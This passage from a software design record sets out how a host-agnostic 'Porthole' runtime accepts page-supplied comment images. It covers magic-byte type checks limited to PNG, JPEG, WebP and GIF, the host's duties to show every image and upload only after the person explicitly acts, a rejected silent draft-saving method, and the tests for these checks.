   first 12 bytes to sniff the magic header (`commentImageTypeOf`), and admits only **PNG, JPEG,
   WebP, and GIF** (`COMMENT_IMAGE_TYPES`) — explicitly refusing SVG, HTML, and arbitrary bytes
   before decoding the full payload or calling any handler. The host handler receives
   `images?: readonly CommentImage[]` where each entry has `{ type, bytes: Uint8Array, name? }` with
   the host-verified MIME type.
3. **Host duties (extends P108 / P109 / THREAT_MODEL §6 & §7).**
   - **Never upload on `comments.open`:** the host keeps page-supplied images as local, un-uploaded
     files in the armed `fromPage` composer (revoking temporary object URLs on close/replace). Images
     are uploaded and posted/saved **only after the person explicitly acts** (Send / Save Draft)
     past the 500 ms press guard.
   - **Show every image in full:** render all 1–4 thumbnails visibly in the composer with a clear
     remove control on each (never hide images behind a `+N` counter before confirmation), so a
     malicious page cannot smuggle an unseen image.
   - **Never clobber the person's work:** extend P109's rule so `comments.open` never replaces or
     appends to a composer where the person has already typed text or attached their own images.

**Rejected.** A silent `comments.saveDraft(anchor, { draft, images })` method (lets an untrusted
page upload to server storage and smuggle unreviewed drafts/images into a batch review without host
confirmation); a Raft-specific `asDraft` UI button hint in the host-agnostic Porthole contract;
accepting SVG or trusting `Blob.type`.

**Tested.** `test/runtime.test.ts` (P162: all 4 types verified by magic bytes, macOS `U+202F` file
name, `[]` omitted, images without text, `>4` / `>10 MiB` → `too_large`, SVG/HTML/truncated
WebP/empty/bad base64/sparse/bad name → `invalid`, zero handler calls); `leak/served/runtime.spec.ts`
(real-browser clicks with valid `File`/`Uint8Array`, disguised SVG-as-PNG, fake JPEG, non-array,
non-blob, 5 images); negative control `comment-images` (disabling magic-byte sniffing fails the
served probe); `types/runtime/v1/check.ts` and `defineRuntimeConformance`.
